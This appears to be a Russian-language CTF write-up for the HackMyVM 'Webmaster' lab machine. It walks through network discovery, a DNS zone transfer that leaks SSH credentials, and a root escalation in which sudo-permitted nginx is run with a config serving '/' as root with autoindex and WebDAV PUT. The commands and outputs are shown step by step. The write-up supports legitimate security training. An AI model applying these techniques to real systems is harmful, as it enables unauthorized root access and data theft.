---
layout: post
title: Webmaster — разбор машины HackMyVM
date: 2026-12-08 12:00:00
last_modified_at: 2026-12-08 12:00:00
categories:
  - CTF
  - HackMyVM
tags:
  - linux
  - pentest
  - privilege-escalation
  - web-security
  - ctf
  - hackmyvm
description: Получаем полный доступ к машине Webmaster с HackMyVM
---

| Машина    | Автор | Категория | Платформа |
| --------- | ----- | --------- | --------- |
| Webmaster | sml   | Easy      | HackMyVM  |

## Адрес

Находим IP адрес машины с помощью `fping`.

```sh
fping -ag 192.168.122.0/24 2>/dev/null
```

```text
192.168.122.1
192.168.122.18
192.168.122.184
```

Адрес нужной машины: `192.168.122.18`.

## Сканирование портов

Выполним сканирование открытых TCP портов.

```sh
nmap -sV -p- -T4 192.168.122.18
```

```text
Starting Nmap 7.991 ( https://nmap.org ) at 2026-12-08 23:04 +0300
Nmap scan report for webmaster (192.168.122.18)
Host is up (0.000022s latency).
Not shown: 65532 closed tcp ports (reset)
PORT   STATE SERVICE VERSION
22/tcp open  ssh     OpenSSH 7.9p1 Debian 10+deb10u2 (protocol 2.0)
53/tcp open  domain  Eero device dnsd
80/tcp open  http    nginx 1.14.2
MAC Address: 52:54:00:DB:88:0B (QEMU virtual NIC)
Service Info: OS: Linux; Device: WAP; CPE: cpe:/o:linux:linux_kernel

Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
Nmap done: 1 IP address (1 host up) scanned in 6.97 seconds
```

Видим отрытые порты:

- **22** — стандартный порт для доступа по SSH;
- **53** — стандартный TCP порт DNS;
- **80** — стандартный порт HTTP.

## Web

Получим стартовую страницу.

```sh
curl http://192.168.122.18
```

```html
 <img src="comic.png" alt="comic">
<!--webmaster.hmv-->
```

На странице изображение и комментарий.

![comic](/assets/img/hmv-webmaster/comic.png)

## DNS

Из подсказки на изображении узнаём, что пароль может храниться в `TXT` записи в DNS, который торчит из машины.
А комментарий намекает на домен: `webmaster.hmv`.

Запросим TXT по домену.

```sh
dig  @192.168.122.18 webmaster.hmv TXT
```

```text
; <<>> DiG 9.20.31-1-Debian <<>> TXT webmaster.hmv @192.168.122.18
; (1 server found)
;; global options: +cmd
;; Got answer:
;; ->>HEADER<<- opcode: QUERY, status: NOERROR, id: 41494
;; flags: qr aa rd; QUERY: 1, ANSWER: 0, AUTHORITY: 1, ADDITIONAL: 1
;; WARNING: recursion requested but not available

;; OPT PSEUDOSECTION:
; EDNS: version: 0, flags:; udp: 4096
; COOKIE: ca085421fd9e29570fd393d46b186fa5e7f474bf16f0ba1b (good)
;; QUESTION SECTION:
;webmaster.hmv.                 IN      TXT

;; AUTHORITY SECTION:
webmaster.hmv.          604800  IN      SOA     ns1.webmaster.hmv. root.webmaster.hmv. 2 604800 86400 2419200 604800

;; Query time: 0 msec
;; SERVER: 192.168.122.18#53(192.168.122.18) (UDP)
;; WHEN: Tue Dec 08 23:59:17 MSK 2026
;; MSG SIZE  rcvd: 115
```

Видим, что зона обслуживается, но записей нет. Попытаемся получить всю DNS зону, используя запрос `AXFR`.
Обычно такие запросы приводят к ответам `Transfer failed` и служат для трансфера зоны от одного провайдера к другому.

```sh
dig @192.168.122.18 webmaster.hmv AXFR
```

```text
; <<>> DiG 9.20.31-1-Debian <<>> @192.168.122.18 webmaster.hmv AXFR
; (1 server found)
;; global options: +cmd
webmaster.hmv.          604800  IN      SOA     ns1.webmaster.hmv. root.webmaster.hmv. 2 604800 86400 2419200 604800
webmaster.hmv.          604800  IN      NS      ns1.webmaster.hmv.
ftp.webmaster.hmv.      604800  IN      CNAME   www.webmaster.hmv.
john.webmaster.hmv.     604800  IN      TXT     "Myhiddenpazzword"
mail.webmaster.hmv.     604800  IN      A       192.168.0.12
ns1.webmaster.hmv.      604800  IN      A       127.0.0.1
www.webmaster.hmv.      604800  IN      A       192.168.0.11
webmaster.hmv.          604800  IN      SOA     ns1.webmaster.hmv. root.webmaster.hmv. 2 604800 86400 2419200 604800
;; Query time: 0 msec
;; SERVER: 192.168.122.18#53(192.168.122.18) (TCP)
;; WHEN: Wed Dec 09 00:01:19 MSK 2026
;; XFR size: 8 records (messages 1, bytes 274)
```

Есть TXT запись с паролем. Имя пользователя указано в сабдомене.

- Имя пользователя: `john`
- Пароль: `Myhiddenpazzword`

## Доступ

Идём с полученными учётными данными по SSH.

```sh
ssh john@192.168.122.18
```

Осматриваемся.

```sh
id
```

```text
uid=1000(john) gid=1000(john) groups=1000(john),24(cdrom),25(floppy),29(audio),30(dip),44(video),46(plugdev),109(netdev)
```

```text
$ ls -la
total 40
drwxr-xr-x 3 john john 4096 Dec  8 16:19 .
drwxr-xr-x 3 root root 4096 Dec  4  2020 ..
-rw-r--r-- 1 john john  220 Dec  4  2020 .bash_logout
-rw-r--r-- 1 john john 3526 Dec  4  2020 .bashrc
-rwxr-xr-x 1 john john 1920 Dec  5  2020 flag.sh
drwxr-xr-x 3 john john 4096 Dec  5  2020 .local
-rw-r--r-- 1 john john  807 Dec  4  2020 .profile
-rw-r--r-- 1 john john  113 Dec  8 16:23 root-nginx.conf
-rw------- 1 john john    9 Dec  5  2020 user.txt
-rw------- 1 john john  110 Dec  5  2020 .Xauthority
```

Забираем пользовательский флаг.

```sh
cat user.txt
```

```text
HMVdnsyo
```

Проверяем права на `sudo`.

```sh
sudo -l
```

```text
Matching Defaults entries for john on webmaster:
    env_reset, mail_badpass, secure_path=/usr/local/sbin\:/usr/local/bin\:/usr/sbin\:/usr/bin\:/sbin\:/bin

User john may run the following commands on webmaster:
    (ALL : ALL) NOPASSWD: /usr/sbin/nginx
```

Пользователю разрешено запускать `nginx` от `sudo` без пароля.

Смотрим на странный скрипт `flag.sh`.

```sh
cat flag.sh
```

```sh
#!/bin/bash
echo '\033[0;35m
                                   .     **
                                *           *.
                                              ,*
                                                 *,
                         ,                         ,*
                      .,                              *,
                    /                                    *
                 ,*                                        *,
               /.                                            .*.
             *                                                  **
             ,*                                               ,*
                **                                          *.
                   **                                    **.
                     ,*                                **
                        *,                          ,*
                           *                      **
                             *,                .*
                                *.           **
                                  **      ,*,
                                     ** *,     \033[0m'



echo "-------------------------"
echo "\nPWNED HOST: $(hostname)"
echo "\nPWNED DATE: $(date)"
echo "\nWHOAMI: $(id)"
echo "\nFLAG: $(cat root.txt 2>/dev/null || cat user.txt 2>/dev/null || echo "Keep trying.")"
echo "\n------------------------"
```

Скрипт нам не поможет, поэтому воспользуемся предоставленным nginx. Запустим сервер в режиме `autoindex` на корневую директорию машины.

```sh
cat >./root-nginx.conf <<EOF
user root;
http {
  server {
    listen 8080;
    root /;
    autoindex on;
    dav_methods PUT;
  }
}
events {}
EOF
```

Забираем флаг `root`.

```sh
curl http://192.168.122.18:8080/root/root.txt
```

```text
HMVnginxpwnd
```
